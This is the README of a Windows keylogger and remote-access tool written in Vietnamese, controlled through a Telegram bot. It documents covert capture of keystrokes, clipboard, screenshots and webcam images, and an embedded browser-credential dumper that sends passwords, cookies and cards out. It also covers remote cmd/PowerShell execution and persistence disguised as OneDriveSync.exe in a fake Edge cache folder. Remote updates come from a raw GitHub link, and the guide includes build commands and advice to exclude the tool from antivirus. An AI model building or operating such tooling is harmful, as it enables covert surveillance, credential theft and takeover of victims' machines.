# Keylogger Giám Sát và Điều Khiển Từ Xa Qua Telegram (`klg.py`)

Dự án là một công cụ giám sát và thu thập thông tin hoạt động máy tính chạy ngầm trên Windows (phục vụ mục đích nghiên cứu an ninh mạng, kiểm soát nội bộ hoặc sao lưu cá nhân). Hệ thống được lập trình tối ưu bằng Python, hỗ trợ lưu trữ cục bộ khi mất mạng và điều khiển từ xa thời gian thực qua Telegram Bot API.

---

## 🚀 Các Tính Năng Nổi Bật

1. **Giám Sát Phím & Clipboard An Toàn**:
   * Ghi nhận phím bấm thời gian thực, lọc sạch các ký tự điều khiển ASCII rác (ví dụ: `\x01` đại diện cho tổ hợp Ctrl+A).
   * Lắng nghe Clipboard (Bộ nhớ tạm sao chép). Tự động bỏ qua nếu độ dài văn bản sao chép vượt quá **2000 ký tự** để bảo vệ hiệu năng và tránh phình dung lượng bộ đệm.

2. **Chụp Màn Hình & Webcam Định Kỳ**:
   * Tự động chụp ảnh màn hình định kỳ (mặc định 30 giây).
   * Đóng gói và gửi báo cáo phím kèm ảnh màn hình về Telegram theo chu kỳ (mặc định 120 giây).
   * Chụp ảnh webcam thời gian thực qua lệnh Telegram (sử dụng API Windows native qua ctypes, bỏ qua an toàn và không cần cài đặt OpenCV hay thư viện ngoài).

3. **Thu Thập Dữ Liệu Trình Duyệt**:
   * Tích hợp sẵn công cụ **HackBrowserData** (`HackBrowserData/hack-browser-data.exe`), được nén xz rồi nhúng thẳng vào `setup.exe` dưới dạng **resource RCDATA** (type 10, tên `HACKBROWSERDATA`) khi đóng gói — trên máy mục tiêu không có file `.exe` nào nằm cạnh tool.
   * Lệnh `/browser` giải nén binary từ resource ra một thư mục tạm (`%TEMP%\klg_hbd_*`), chạy `hack-browser-data.exe dump -b all -c all -f json --zip` để trích xuất **cookie, password, history, bookmark, autofill, thẻ, lượt tải** của toàn bộ trình duyệt và profile trên máy mục tiêu, nén thành `results.zip` và gửi về Telegram; xong việc thì xóa cả thư mục tạm lẫn file nén.

4. **Điều Khiển Đích Danh Trên Nhiều Thiết Bị (Multi-Client Targeting)**:
   * Nếu chạy tool trên nhiều máy tính khác nhau dưới cùng một Bot Token, bạn có thể gửi lệnh điều khiển đích danh một máy bằng cách thêm hậu tố `@Tên_Máy` (ví dụ: `/webcam @Laptop-A`).
   * Các tin nhắn phản hồi từ tool gửi về Telegram luôn được dán nhãn in đậm tên máy ở đầu tin nhắn (ví dụ: `[Laptop-A] 📷 Webcam Captured`) để dễ dàng quản lý.

5. **Bảng Điều Khiển Nút Bấm Inline (Interactive Panel)**:
   * Khi gửi lệnh `/status`, mỗi máy online sẽ trả về một **Thẻ trạng thái** kèm hệ thống nút bấm tương tác nhanh bên dưới. Bấm nút dưới thẻ của máy nào thì lệnh chỉ thực thi trên máy đó, không bị chồng chéo.
   * Menu lệnh nhanh ở góc trái thanh chat (khi gõ `/`) tự động cấu hình tối giản gồm `/list`, `/status` và `/help` để tránh vô tình gửi lệnh hàng loạt.
   * Hỗ trợ lệnh `/list` để hiển thị nhanh danh sách tất cả các thiết bị đang online dưới dạng các nút bấm chứa tên máy trực quan để chọn xem status nhanh chóng.

6. **Chạy Ẩn Khởi Động Cùng Windows (Startup) & Tự Dọn Dẹp**:
   * Tự động sao chép chính nó vào thư mục Startup dưới tên giả lập `OneDriveSync.exe` để duy trì hoạt động ngầm mỗi khi khởi động máy.
   * Tích hợp cơ chế tự dọn dẹp (Self-deletion) để tự động xóa file chạy tải về gốc sau khi nhân bản thành công vào Startup.

7. **Lưu Trữ Tạm Thời & Gửi Bù Khi Mất Mạng (Outbox Queue)**:
   * Khi máy mục tiêu mất kết nối Internet, ảnh màn hình và log phím được mã hóa lưu trữ tạm thời tại thư mục Cache ẩn của hệ thống.
   * Khi có mạng trở lại, hệ thống tự động quét và gửi bù dữ liệu cũ (mặc định thử lại mỗi 60 giây).

8. **Cơ Chế Tự Hủy An Toàn (Self-Destruct)**:
   * Lệnh `/destruct` sẽ tạo một script batch độc lập chạy ngầm để giải phóng tiến trình, xóa file thực thi gốc, xóa file khởi động cùng Windows, xóa toàn bộ thư mục dữ liệu cache tạm thời và tự xóa chính nó để không để lại bất kỳ dấu vết nào.
   * Yêu cầu nhập đúng cú pháp `/destruct Y @Tên_Máy` để xác nhận thực hiện nhằm tránh vô tình bấm nhầm.

9. **Thực Thi Lệnh Shell Từ Xa**:
   * Hỗ trợ chạy các lệnh Command Prompt (`cmd <lệnh>`) hoặc PowerShell (`ps <lệnh>`) trực tiếp từ Telegram và trả về kết quả phản hồi tức thời. Cú pháp thiếu tham số sẽ trả về hướng dẫn sử dụng, lệnh không hợp lệ sẽ được báo lại thay vì im lặng.

10. **Cơ Chế Chống Trôi & Tự Phục Hồi (Hardening)**:
    * **Mutual Exclusion**: Dùng Windows Named Mutex để đảm bảo chỉ một tiến trình chạy tại một thời điểm, chống nhân bản trùng khi cả bản gốc và bản Startup cùng khởi động (tránh `WinError 32`).
    * **Thread Watchdog**: Ba luồng poll Telegram / chụp màn hình / ghi phím được giám sát và tự khởi động lại nếu bất ngờ crash hoặc thoát. Thời gian chờ tăng dần theo cấp số nhân (5s → 10s → 20s → 40s → tối đa 60s) để tránh spam log khi một luồng hỏng vĩnh viễn, và tự reset về 5s khi luồng chạy ổn định trên 60 giây.
    * **Giới hạn lưu trữ**: Định kỳ 5 phút dọn ảnh cũ, tỉa `outbox`/`debug.log`/bộ đệm phím theo ngưỡng dung lượng (luôn giữ lại `keylog_pending.txt` chứa log chưa gửi được).
    * **Chia nhỏ tin nhắn HTML an toàn**: Log dài được cắt thành nhiều phần dưới 4096 ký tự, tự đóng/mở lại thẻ `<pre>/<b>` ở ranh giới để Telegram không báo lỗi parse.

---

## 📁 Cấu Trúc Thư Mục Hoạt Động

Dữ liệu của công cụ được ẩn và lưu trữ tại đường dẫn hệ thống:
`%LOCALAPPDATA%\Microsoft\EdgeCache` (Thư mục ẩn giả lập Edge Cache để tránh bị người dùng phát hiện).

* `EdgeCache/` (Thư mục gốc)
  * `state.json` (Lưu trạng thái offset tin nhắn Telegram, các mốc thời gian gửi và cấu hình khoảng thời gian gửi/chụp).
  * `debug.log` (Lưu thông tin vận hành hệ thống).
  * `keylog_buffer.txt` (Bộ đệm lưu tạm phím bấm trước khi gửi).
  * `screenshots/` (Thư mục lưu trữ tạm thời ảnh màn hình/webcam).
  * `outbox/` (Thư mục hàng đợi chứa file chờ gửi bù khi mất mạng, gồm cả `keylog_pending.txt`).
  * `browser_dump/` (Thư mục tạm chứa `results.zip` do HackBrowserData tạo ra ở lệnh `/browser`, bị xóa ngay sau khi gửi).

---

## 🛠️ Cài Đặt & Cấu Hình

### 1. Cài đặt các thư viện cần thiết:
```bash
pip install -r requirements.txt
```
*Lệnh `/browser` dùng file `HackBrowserData/hack-browser-data.exe` có sẵn trong dự án (khi chạy `python klg.py`), còn bản `setup.exe` đã nhúng sẵn binary này vào resource nên máy mục tiêu không cần file rời. Không cần cài thêm trình duyệt hay thư viện điều khiển trình duyệt.*

### 2. Cấu hình biến môi trường trong mã nguồn `klg.py`:
Mở file [klg.py](file:///c:/Users/MTC%20PC/Downloads/vibe/klg/klg.py) và cấu hình thông tin Telegram của bạn trong file `config.py` (hoặc các biến đầu file):
* `BOT_TOKEN`: Token của Telegram Bot tạo từ BotFather.
* `CHAT_ID`: ID tài khoản Telegram nhận thông báo.

---

## 🤖 Danh Sách Lệnh Điều Khiển Qua Telegram

Bạn có thể gửi lệnh trực tiếp hoặc bấm qua Menu ở góc trái chat Telegram:

| Lệnh | Mô tả | Định dạng cụ thể |
| :--- | :--- | :--- |
| `/list` | Liệt kê nhanh danh sách các thiết bị đang online dưới dạng các nút bấm chứa tên máy trực quan. | `/list` |
| `/status` | Xem trạng thái hoạt động, thời gian chạy và hiển thị bảng nút bấm điều khiển của từng máy. | `/status` hoặc `/status @Tên_Máy` |
| `/webcam` | Yêu cầu máy mục tiêu chụp ảnh webcam và gửi về. | `/webcam` hoặc `/webcam @Tên_Máy` |
| `/screen` | Chụp màn hình ngay lập tức (không chờ chu kỳ tự động) và gửi về Telegram. | `/screen` hoặc `/screen @Tên_Máy` |
| `/browser` | Chạy HackBrowserData để trích xuất cookie, password, history, bookmark... của mọi trình duyệt rồi gửi file nén `results.zip` về Telegram. | `/browser` hoặc `/browser @Tên_Máy` |
| `/clear` | Dọn dẹp sạch sẽ các ảnh màn hình tạm thời, outbox lỗi và làm trống bộ đệm phím bấm. | `/clear` hoặc `/clear @Tên_Máy` |
| `/name` | Xem tên máy hiện tại hoặc đổi tên đại diện (Alias) cho máy. | `/name` hoặc `/name <tên_mới> @Tên_Cũ` |
| `/interval` | Xem hoặc thay đổi thời gian định kỳ chụp màn hình (`screenshot`), gửi logs (`keylog`), quét thử lại (`outbox`). | `/interval <loại> <giây> @Tên_Máy` |
| `/pause` | Tạm dừng các hoạt động giám sát ngầm (keylog, chụp màn hình, kiểm tra clipboard) nhưng vẫn giữ kết nối nhận lệnh Telegram. | `/pause` hoặc `/pause @Tên_Máy` |
| `/resume` | Tiếp tục (chạy lại) các hoạt động giám sát ngầm đã bị tạm dừng. | `/resume` hoặc `/resume @Tên_Máy` |
| `/auth` | Chuyển quyền điều khiển tool sang tài khoản Telegram mới nếu tài khoản cũ bị khóa (die). | `/auth <secret_key>` |
| `/update` | Cập nhật file `.exe` phiên bản mới từ Telegram hoặc tải về trực tiếp từ link trực tiếp ngoài. | Đính kèm file với caption: <code>/update @Tên_Máy</code> hoặc gửi lệnh: <code>/update &lt;direct_link&gt; @Tên_Máy</code> |
| `/cmd <lệnh>` | Chạy lệnh CMD (Command Prompt) trên máy mục tiêu và gửi kết quả về Telegram. | `/cmd <lệnh>` hoặc `/cmd <lệnh> @Tên_Máy` |
| `/ps <lệnh>` | Chạy lệnh PowerShell trên máy mục tiêu và gửi kết quả về Telegram. | `/ps <lệnh>` hoặc `/ps <lệnh> @Tên_Máy` |
| `/destruct` | Kích hoạt tự hủy tool, xóa sạch file chạy, Registry Startup và thư mục Cache lưu trữ (Yêu cầu nhập chữ Y để xác nhận). | `/destruct Y @Tên_Máy` |
| `/debug` | Gửi 50 dòng cuối của `debug.log` để chẩn đoán sự cố. | `/debug @Tên_Máy` |
| `/help` | Hiển thị bảng hướng dẫn sử dụng chi tiết này. | `/help` hoặc `/help @Tên_Máy` |

> Link cập nhật trực tiếp cho `/update`: `https://raw.githubusercontent.com/nauquu/vqnklgr/main/setup.exe`

---

## 📦 Hướng Dẫn Đóng Gói Thành File `.exe` Chạy Độc Lập

Để thuận tiện nhất cho việc biên dịch và tối ưu hóa dung lượng (giảm từ 100MB xuống còn **47MB**), dự án đi kèm một script đóng gói tự động **`build.bat`**.

### Cách Đóng Gói Nhanh (Khuyên Dùng):
1. Mở PowerShell hoặc Command Prompt tại thư mục chứa dự án: `c:\Users\MTC PC\Downloads\vibe\klg`
2. Nhấp đúp chuột chạy trực tiếp file **`build.bat`** (hoặc chạy qua cmd: `.\build.bat`).
3. Script sẽ tự động:
   * Kích hoạt môi trường ảo sạch `clean_env/` (đã dựng sẵn các gói thư viện tối giản, không chứa OpenCV, NumPy giúp giảm 50% dung lượng).
   * Thực hiện đóng gói mã nguồn thành file chạy ẩn ngầm không có màn hình đen console.
   * Di chuyển file chạy thành phẩm ra thư mục gốc dưới tên: **`klg/setup.exe`**.
   * Tự động xóa sạch toàn bộ thư mục và file rác sinh ra trong quá trình biên dịch (`build/`, `dist/`, `setup.spec`).

---

### Hướng Dẫn Đóng Gói Thủ Công (Bản Đầy Đủ):
Nếu muốn tự cài đặt và đóng gói thủ công, sử dụng các lệnh sau:
```bash
# 1. Cài đặt pyinstaller
pip install pyinstaller

# 2. Nén hack-browser-data.exe thành payload xz (~3.3 MB) để nhúng vào resource
python -c "import lzma,pathlib;pathlib.Path('hbd_payload.xz').write_bytes(lzma.compress(pathlib.Path('HackBrowserData\\hack-browser-data.exe').read_bytes(),preset=6))"

# 3. Chạy lệnh compile loại bỏ các thư viện đồ họa OpenCV/NumPy cồng kềnh
pyinstaller --onefile --noconsole --clean --name setup --resource "hbd_payload.xz,10,HACKBROWSERDATA" --hidden-import pynput.keyboard._win32 --exclude-module numpy --exclude-module cv2 klg.py

# 4. Xóa payload tạm sau khi build
del hbd_payload.xz
```
* `--resource "hbd_payload.xz,10,HACKBROWSERDATA"` nhúng payload vào `setup.exe` dưới dạng resource **RCDATA** (type 10) tên `HACKBROWSERDATA` — tool chỉ đọc resource này, giải nén ra `%TEMP%\klg_hbd_*` lúc chạy `/browser` rồi xóa ngay sau đó. Thiếu cờ này, `/browser` sẽ báo không giải nén được binary.
* **Lưu ý:** `--resource` phải trỏ tới file **không phải PE** (ở đây là `hbd_payload.xz`); nếu trỏ trực tiếp vào `hack-browser-data.exe`, PyInstaller nhận diện đó là file PE và chỉ copy resource bên trong nó (rỗng) nên `setup.exe` sẽ thiếu payload.

* File đầu ra sẽ là `setup.exe`. Bạn có thể đổi tên thành `OneDriveSync.exe` hoặc bất kỳ tên nào khác và khởi chạy trên máy mục tiêu.
* **Lưu ý Quan Trọng**: Hãy thêm thư mục chứa file `.exe` hoặc bản sao tại Startup (`%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\OneDriveSync.exe`) vào danh sách loại trừ (Exclusion) của Windows Defender hoặc phần mềm Antivirus trên máy thử nghiệm để tránh bị chặn chạy ngầm.
